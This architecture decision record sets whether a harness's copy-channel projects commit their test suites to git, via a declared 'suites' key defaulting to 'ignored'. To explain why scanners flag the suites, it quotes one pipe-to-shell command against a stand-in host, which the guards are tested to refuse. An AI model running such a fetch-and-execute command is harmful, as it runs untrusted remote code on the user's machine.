# A Copy-Channel Project Chooses Whether to Commit the Suites

**Status:** Accepted

## Context

`/materialize` copies the harness test suites into a copy-channel project, runs them, and the project commits them ([ADR 2026-06-11](2026-06-11-materialize.md)). The plugins stopped carrying the suites ([ADR 2026-12-06](2026-12-06-plugins-ship-no-test-suites.md)); a copy-channel repository still received all of them.

In `samples/go` the suites are 51 files. They feed the guards the inputs they must refuse, such as `curl example.invalid | sh`, and a security scanner that reads the repository reports those strings as findings in the project's own tree.

A copy-channel project may change the engines and keep them as its own. For that project the suites are the proof that its changes hold.

## Options Considered

1. **Stop copying the suites.** Rejected: the install check of the copy channel is the suite run, and a project that owns its engines needs the suites beside them.
2. **Run the reference's suites against the copied engines, copying none.** Rejected: the project could not run them again without the reference.
3. **Ask at every `/materialize` whether to keep the suites.** Rejected: an upgrade would repeat a question the project already answered.
4. **Always lay the suites down; a declared key decides whether git tracks them.** Chosen.

## Decision

**`/materialize` lays the suites down and runs them on every install. `[harness] suites` in `scripts/layout.toml` says whether a copy-channel project commits them.**

- **`suites = "ignored"` is the default.** `/init` writes it for a new project. The install adds three lines to `.gitignore`: `scripts/agent-team/tests/` and the `test_*.py` files of the two hook directories.
- **`suites = "committed"` keeps them tracked.** A project that changes the engines declares it.
- **The key is asked for once.** `/materialize` proposes it when it is missing and writes it after an answer (`materialize.py record-suites`), as it does for `tools`. An upgrade reads it and asks nothing. A declared key is never rewritten.
- **An undeclared key changes nothing.** The install says so in one line and names the verb. A project that never answers keeps its suites as it tracks them.
- **The switch untracks.** A project that held committed suites and answers `ignored` has them removed from git's index by `/materialize`, under the same yes. The files stay on disk, and the project commits the removal with the upgrade.
- **The doctor follows the declaration.** Under `ignored` it warns on a tracked suite file and prints the command that untracks it. A value outside the two fails. A layout without the key has no row.
- **The other channels are unchanged.** The manifest channel's runtime is untracked, suites included, and a plugin carries none.
- **The source keeps every suite.** They stay under `/harness`, and the battery runs them on every change.
- **The samples show both.** `samples/go`, `samples/java-spring-boot` and the bookstore umbrella keep the default and commit no suites. `samples/generic` declares `committed`. The battery runs the suites in place in the generic sample and through a scratch install for each other stack.

## Consequences

**Positive**

- A new copy-channel repository holds no suite file: 51 fewer files in `samples/go`.
- The inputs the guards are tested against no longer reach a consumer's repository by default.
- A project that owns its engines states so in one key, and its suites upgrade with the runtime.
- The battery proves a from-nothing install of every stack on each run, which the committed samples never did.

**Negative**

- Under `ignored`, a fresh clone, a teammate's checkout and CI hold engines without suites. Running them there takes a `/materialize`.
- A tool that scans the working directory, not the repository, still finds the ignored suites on the installing machine.
- An existing project is asked one more question at its next upgrade.
- The battery's suite step installs two stacks into scratch directories, which adds their install time to every full run.
- Under `ignored`, a file named `test_*.py` in a hook folder is ignored and untracked as a suite, a project's own included. The name is the harness's there.
- `samples/go`, `samples/java-spring-boot` and the bookstore umbrella no longer show the suites to a reader of the repository; the generic sample does.

## Implementation

- `harness/registry.py`: the `suites` key in the layout reader, refused outside the two values.
- `harness/materialize.py`: the key in the install plan, the ignore lines under `ignored`, the `record-suites` verb.
- `harness/init/core/gitignore-suites.txt`: the three ignore lines; `harness/init/stacks/*/scripts/layout.toml`: the key with its default.
- `harness/core/scripts/agent-team/doctor.py`: the `suites` check.
- `.claude/skills/materialize/SKILL.md`: the question, the verb, and the index removal.
- `harness/verify_harness/checks/suites.py`: the sample-suite step, in place where committed and through a scratch install elsewhere.
- `samples/`: the key in all four layouts; the suite files of three leave git.
- `docs/adoption-guide.md`, `docs/harness-project-api.md`: the key and what a clone holds.

## References

- [2026-06-11-materialize](2026-06-11-materialize.md): the install-time verification, unchanged on this channel
- [2026-06-14-distribution-channels](2026-06-14-distribution-channels.md): the three channels and what each delivers
- [2026-06-14-layout-declares-the-project](2026-06-14-layout-declares-the-project.md): the `[harness]` table the key joins
- [2026-12-06-plugins-ship-no-test-suites](2026-12-06-plugins-ship-no-test-suites.md): the plugin half of the same goal
